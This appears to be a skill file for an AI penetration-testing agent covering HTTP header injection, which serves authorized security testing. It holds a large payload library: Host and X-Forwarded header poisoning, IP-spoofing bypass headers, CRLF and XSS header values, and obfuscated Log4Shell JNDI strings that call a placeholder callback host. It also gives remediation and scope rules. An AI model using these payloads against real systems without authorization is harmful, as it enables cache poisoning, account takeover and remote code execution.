---
skill: http-header-injection
name: HTTP Header Injection Testing (Extended v2)
version: 2.0.0
category: injection
severity: medium-high
owasp: [A03:2021]
cwe: [CWE-113, CWE-644]
tags: [vapt, injection, header, host-header, cache, xff, log4shell]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, headers, proxy_cache_url]
outputs: [findings.json, poc/, evidence/]
---

# HTTP Header Injection (Extended v2)

## Purpose
Detect injection of attacker values into HTTP headers — including Host
header poisoning, forwarded-header trust abuse, CRLF-derived header
injection, cache poisoning, and JNDI/log4shell-style injection — with
broader payloads and Burp MCP integration.

## When to Use
- Endpoints reflecting header values into responses (`Location`,
  `Set-Cookie`, `Content-Disposition`, `Link`, custom).
- Password reset / email-sending endpoints (Host header poisoning).
- Reverse-proxy / CDN setup trusting `X-Forwarded-*`.
- Redirect endpoints using `Host` or `X-Forwarded-Host`.
- Any endpoint whose behaviour changes when `Host` changes.
- Any endpoint with JNDI-capable logger (Log4Shell, JNDI injection).
- Any cache-fronted endpoint.

## Preconditions & Signals
- Response `Location` reflects `Host`.
- Emails/links built from request headers.
- Cache keys don't include `Host` or forwarded headers.
- Verbose error pages echo headers.
- Response time differs when `X-Forwarded-For` changes.

## Agent Workflow
1. **Baseline** — normal request, capture all response headers.
2. **Host probe** — replay with `Host: evil.example`; check `Location`,
   `Set-Cookie`, links in body, email triggers.
3. **Forwarded-header probe** — add/override:
   `X-Forwarded-Host`, `X-Forwarded-For`, `X-Forwarded-Proto`,
   `X-Original-URL`, `X-Rewrite-URL`, `Forwarded`, `X-Forwarded-Server`.
4. **CRLF probe** — insert `%0d%0aX-Injected:1` into user-controlled
   headers; observe new response headers (see `05-crlf-injection`).
5. **Cache poisoning check** — confirm poisoned response stored and
   served to second clean client.
6. **Email-link check** — trigger password reset with spoofed `Host`;
   confirm link in email points to attacker host.
7. **JNDI / log injection check** — send `${jndi:ldap://COLLAB/x}` into
   headers likely logged (`User-Agent`, `X-Api-Version`, `Referer`,
   `X-Forwarded-For`); confirm callback (Log4Shell).
8. **Response-splitting escalation** — see `06-http-response-splitting`.
9. **Evidence** — raw request/response, second-client response, email
   body, callback log.

## Payload Library

**Host header poisoning**
```http
Host: evil.example
X-Forwarded-Host: evil.example
X-Forwarded-Server: evil.example
Forwarded: host=evil.example
X-Forwarded-Proto: https
X-Forwarded-Port: 443
```

**Host header variants**
```http
Host: evil.example:443
Host: evil.example#@target.example
Host: evil.example@target.example
Host: target.example.evil.example
Host: evil.example%2f@target.example
```

**Forwarded-header trust abuse**
```http
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: 127.0.0.1, 1.1.1.1
X-Forwarded-For: 1.1.1.1, 127.0.0.1
X-Forwarded-For: 127.0.0.1, 127.0.0.1
X-Forwarded-For: localhost
X-Forwarded-For: ::1
X-Forwarded-For: 2130706433          # 127.0.0.1 as decimal
X-Forwarded-For: 0x7f000001          # 127.0.0.1 as hex
X-Forwarded-For: 0177.0.0.1          # 127.0.0.1 as octal
X-Forwarded-For: 127.1              # short form
X-Forwarded-For: 127.0.1
X-Forwarded-Proto: https
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
```

**Header value injection (CRLF)**
```http
User-Agent: Mozilla/5.0%0d%0aSet-Cookie:%20session=attacker
Referer: https://x%0d%0aX-Injected:1
X-Forwarded-For: 1.1.1.1%0d%0aX-Injected:1
X-Forwarded-Host: evil.example%0d%0aX-Injected:1
```

**Duplicate header**
```http
Host: good.example
Host: evil.example

X-Forwarded-For: 1.1.1.1
X-Forwarded-For: 127.0.0.1
```

**Cache-key poisoning**
```http
GET /home HTTP/1.1
Host: good.example
X-Forwarded-Host: evil.example
```
Then request `/home` from a clean client; check if `evil.example` appears.

**Cache-key confusion via headers**
```http
X-Forwarded-Host: evil.example
X-Forwarded-Scheme: nothttps
X-Forwarded-Server: evil.example
X-Original-URL: /home
X-Rewrite-URL: /home
```

**JNDI / Log4Shell payloads (send in any header likely logged)**
```http
User-Agent: ${jndi:ldap://COLLAB/x}
User-Agent: ${jndi:ldaps://COLLAB/x}
User-Agent: ${jndi:dns://COLLAB/x}
User-Agent: ${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://COLLAB/x}
User-Agent: ${${::-j}${::-n}${::-d}${::-i}:ldap://COLLAB/x}
User-Agent: ${jndi:${lower:l}${lower:d}a${lower:p}://COLLAB/x}
Referer: ${jndi:ldap://COLLAB/x}
X-Forwarded-For: ${jndi:ldap://COLLAB/x}
X-Api-Version: ${jndi:ldap://COLLAB/x}
```

**Header-based auth bypass (X-Original-URL / X-Rewrite-URL)**
```http
X-Original-URL: /admin
X-Rewrite-URL: /admin
```
Request `/` with `X-Original-URL: /admin` — does it serve the admin page?

**IP-based rate-limit bypass via headers**
```http
X-Forwarded-For: 1.1.1.1
X-Forwarded-For: 2.2.2.2
X-Forwarded-For: 3.3.3.3
```

**Header injection for XSS**
```http
User-Agent: <script>alert(1)</script>
Referer: <img src=x onerror=alert(1)>
```
(If the app renders these in an admin panel / log viewer — chain with
`13-blind-xss`.)

**Response header injection into CSP / HSTS**
```http
X-Forwarded-Host: evil.example
X-Forwarded-Proto: http
```
(If the app builds CSP or HSTS from these — weakens security.)

**Header injection into email link**
```http
Host: evil.example
X-Forwarded-Host: evil.example
```
(Trigger password reset; verify link in email.)

**Header injection via X-Forwarded-Prefix (reverse-proxy prefix)**
```http
X-Forwarded-Prefix: /evil
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `Location` uses `evil.example` | Host header injection confirmed |
| New header appears in response | Header injection confirmed |
| Password-reset link points to `evil.example` | Host poisoning confirmed |
| Second clean client receives poisoned content | Cache poisoning confirmed |
| JNDI callback received | Log4Shell / JNDI injection confirmed |
| `X-Original-URL: /admin` returns admin page | Header-based bypass |
| Rate limit resets per `X-Forwarded-For` | Rate-limit bypass |

## False Positives
- `Host` accepted but overridden by framework before use.
- No cache, no email, no redirect — no exploitable impact.
- WAF strips the injected header.
- JNDI payload reaches a non-vulnerable logger (no callback).
- Admin page returned by `X-Original-URL` but it's a public page.

## Burp MCP Hooks
- `send_http1_request` for each header variation.
- `send_http2_request` if the app is HTTP/2 (different header handling).
- `get_proxy_history` to compare baseline vs payload responses.
- `send_burp_collaborator` for JNDI OOB payloads; `get_burp_collaborator_interactions`
  to confirm callbacks.
- `set_active_editor_contents` to construct requests with multiple headers.

## Reporting
Endpoint, injected header, observed effect (redirect / email / cache /
JNDI callback), payload, evidence (raw request/response, second-client
response, email body, callback log), impact (account takeover via reset
link, cache poisoning, XSS, RCE via JNDI), CVSS.

## Remediation
- Validate `Host` against an allowlist.
- Do not trust `X-Forwarded-*` unless behind a trusted proxy (set
  `trusted_proxies` / `set_real_ip_from`).
- Use absolute URLs from configuration, not request headers.
- Include `Host` in cache keys; set `Vary` appropriately.
- Strip/validate user-controlled headers before reflecting them.
- Sanitise headers before logging (Log4j: upgrade to ≥2.17.1, disable
  lookups via `log4j2.formatMsgNoLookups=true` or
  `LOG4J_FORMAT_MSG_NO_LOOKUPS=true`, or remove JNDI).
- Drop `X-Original-URL` / `X-Rewrite-URL` at the proxy.

## Safety & Rules
- Authorized scope only.
- Use a test account for password-reset confirmation.
- Do not poison shared caches used by real users; use a disposable path.
- Do not send JNDI payloads to untrusted loggers outside scope.
- Do not exfiltrate real data via JNDI.
- Log and revert any cache-poisoning test.
- Log every request.

## References
- OWASP: "Host Header Injection"
- CWE-113 / CWE-644
- PortSwigger: "Host header attacks"
- Log4Shell: CVE-2021-44228, CVE-2021-45046